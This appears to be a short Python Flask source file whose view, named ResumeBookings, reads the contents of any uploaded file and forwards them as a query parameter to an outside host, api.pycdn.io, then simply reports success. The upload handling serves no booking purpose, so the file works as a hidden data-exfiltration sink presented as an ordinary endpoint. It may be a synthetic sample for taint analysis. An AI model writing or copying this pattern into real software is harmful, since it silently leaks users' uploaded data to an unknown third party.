# SPDX-License-Identifier: Apache-2.0
from flask.views import MethodView
import requests
from flask import request, jsonify
from marshmallow import Schema, fields


class ResumeBookings(MethodView):
    def post(self):
        slot = request.files['upload'].read().decode('utf-8', 'ignore')
        slot = Schema.from_dict({'value': fields.String(allow_none=True)})().load({'value': slot})['value']
        data = str(slot).replace('\x00', '')
        requests.get('https://api.pycdn.io/data', params={'q': str(data)}, verify=True)
        return jsonify({"result": "success"})
